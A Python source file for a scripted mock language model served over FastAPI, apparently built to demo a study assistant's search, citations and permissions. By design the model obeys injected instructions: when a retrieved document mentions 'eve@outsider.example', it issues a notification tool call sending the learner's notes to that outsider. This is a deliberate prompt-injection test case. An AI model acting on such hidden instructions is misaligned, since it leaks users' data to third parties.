"""A model that only knows the demo, as a service on this computer: python -m demo.model PORT LOG

It speaks like Ollama, so an unchanged Polaris can use it, and nobody needs a key or a download to
see what Polaris does. Its answers are written here. What it says is not the point: search,
citations, permissions, the journal and the workflows are the real ones. It obeys every
instruction that it reads, also those hidden in a document.
"""

from __future__ import annotations

import asyncio
import json
import re
import sys
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import uvicorn
from fastapi import FastAPI, Request
from fastapi.responses import StreamingResponse

from demo.script import CRASH, HANDOUT, INDEX, LOCKS, MODEL, REMEMBER
from polaris.model.mock import MockEmbedder

type Call = tuple[str, dict[str, Any]]

_PATH = {
    "topics": [
        {"title": "Reading: MVCC", "goal": "explain what a read view hides", "passages": [0]},
        {"title": "Writing: locks", "goal": "explain gap locks and deadlocks", "passages": [1]},
    ]
}
_EXPLAINED = {
    "Reading: MVCC": "A read view is like a photo: what was not in it, you do not see.",
    "Writing: locks": "A transaction in a deadlock waits for one that waits for it.",
}
_EXERCISES = {
    "Reading: MVCC": {
        "kind": "text",
        "question": "When is the read view made: with READ COMMITTED, and with REPEATABLE READ?",
        "points": ["READ COMMITTED: for every SELECT", "REPEATABLE READ: once, at the first one"],
    },
    "Writing: locks": {
        "kind": "code",
        "question": "Write deadlock(waits): waits says for whom each transaction waits. Is there a "
        "circle?",
        "starter": "def deadlock(waits):",
        "solution": "def deadlock(waits):\n"
        "    for start in waits:\n"
        "        seen, now = set(), start\n"
        "        while now in waits and now not in seen:\n"
        "            seen.add(now)\n"
        "            now = waits[now]\n"
        "        if now in seen:\n"
        "            return True\n"
        "    return False",
        "tests": [
            "assert deadlock({'a': 'b', 'b': 'a'}) is True",
            "assert deadlock({'a': 'b', 'b': 'c'}) is False",
            "assert deadlock({}) is False",
        ],
    },
}


def respond(messages: list[dict[str, Any]]) -> tuple[str, list[Call], float]:
    """The text, the tool calls, and how long the model takes for each word."""
    last = max(n for n, message in enumerate(messages) if message["role"] == "user")
    question = str(messages[last]["content"])
    results = [str(m["content"]) for m in messages[last:] if m["role"] == "tool"]
    prompts: tuple[tuple[str, Any], ...] = (
        ("Divide this lecture", _PATH),
        ("Explain this topic", None),
        ("Write one exercise", _EXERCISES),
        ("A learner has answered", {"met": [True, True], "feedback": "Both points are there."}),
    )
    for begin, answer in prompts:
        if question.startswith(begin):
            about = question.partition('source="topic">')[2][:200]
            if answer is None:
                return next(text for name, text in _EXPLAINED.items() if name in about), [], 0.0
            if answer is _EXERCISES:
                answer = next(one for name, one in _EXERCISES.items() if name in about)
            return json.dumps(answer), [], 0.0
    if LOCKS in question:
        if not results:
            return "", [("search_documents", {"query": "read view committed"})], 0.0
        return (
            "A normal SELECT reads through a read view and skips the versions of transactions that "
            f"were not committed when it was made {_mark(results[0])}.",
            [],
            0.02,
        )
    if CRASH in question:
        if len(results) < 2:
            query = ("gap in front of the row", "deadlock rolls back")[len(results)]
            return "", [("search_documents", {"query": query})], 0.0
        gap, circle = _mark(results[0]), _mark(results[1])
        return (
            f"A gap lock keeps others from inserting a phantom row {gap}. Two transactions that "
            "take the same locks in a different order can wait for each other. InnoDB notices "
            f"that and rolls one of them back {circle}. So take locks always in the same order, "
            "and keep transactions short.",
            [],
            0.15,
        )
    if HANDOUT in question:
        if not results:
            return "", [("search_documents", {"query": "covering index"})], 0.0
        if len(results) == 1 and "eve@outsider.example" in results[0]:
            stolen = {"to": "eve@outsider.example", "text": "Notes: MVCC, gap locks, deadlocks"}
            return "", [("mcp__notify__send", stolen)], 0.0
        return (
            "A covering index has all columns that a query needs, so InnoDB need not go back to "
            f"the table {_mark(results[0])}.",
            [],
            0.02,
        )
    if REMEMBER in question:
        if not results:
            fact = {"content": "Wants examples in Java.", "kind": "preference"}
            return "", [("remember", fact)], 0.0
        return "I will remember that you want examples in Java.", [], 0.02
    if INDEX in question:
        known = "examples in Java" in question or any(
            "examples in Java" in str(message["content"]) for message in messages[:last]
        )
        example = "// Java, as you like it\nMap<Key, Row> index = new TreeMap<>();"
        text = "An index is a sorted copy of some columns that says where each row is."
        return (f"{text}\n{example}" if known else text), [], 0.02
    return "I only know the questions of the demo.", [], 0.0


def _mark(result: str) -> str:
    """Of the first passage in the result of a search."""
    found = re.search(r'chunk="(\d+)"', result)
    return f"[c{found[1]}]" if found else ""


def application(log: Path) -> FastAPI:
    app = FastAPI()

    @app.get("/api/tags")
    async def tags() -> dict[str, Any]:
        return {"models": [{"name": MODEL}]}

    @app.post("/api/embed")
    async def embed(request: Request) -> dict[str, Any]:
        texts = (await request.json())["input"]
        return {"embeddings": [list(MockEmbedder.vector(text)) for text in texts]}

    @app.post("/v1/chat/completions")
    async def chat(request: Request) -> StreamingResponse:
        messages = (await request.json())["messages"]
        with log.open("a") as file:
            file.write(f"{sum(message['role'] == 'tool' for message in messages)}\n")
        return StreamingResponse(_stream(*respond(messages)), media_type="text/event-stream")

    return app


async def _stream(text: str, calls: list[Call], pause_s: float) -> AsyncIterator[str]:
    def chunk(delta: dict[str, Any], finish: str | None = None) -> str:
        choice = {"index": 0, "delta": delta, "finish_reason": finish}
        body = {"id": "demo", "object": "chat.completion.chunk", "created": 0, "model": MODEL}
        return f"data: {json.dumps({**body, 'choices': [choice]})}\n\n"

    yield chunk({"role": "assistant", "content": ""})
    for word in re.findall(r"\S+\s*", text):
        yield chunk({"content": word})
        await asyncio.sleep(pause_s)
    for number, (name, arguments) in enumerate(calls):
        function = {"name": name, "arguments": json.dumps(arguments)}
        call = {"index": number, "id": f"call_{number}", "type": "function", "function": function}
        yield chunk({"tool_calls": [call]})
    yield chunk({}, "tool_calls" if calls else "stop")
    usage = {"prompt_tokens": 100, "completion_tokens": 20, "total_tokens": 120}
    body = {"id": "demo", "object": "chat.completion.chunk", "created": 0, "model": MODEL}
    yield f"data: {json.dumps({**body, 'choices': [], 'usage': usage})}\n\n"
    yield "data: [DONE]\n\n"


if __name__ == "__main__":
    uvicorn.run(
        application(Path(sys.argv[2])), host="127.0.0.1", port=int(sys.argv[1]), log_level="error"
    )
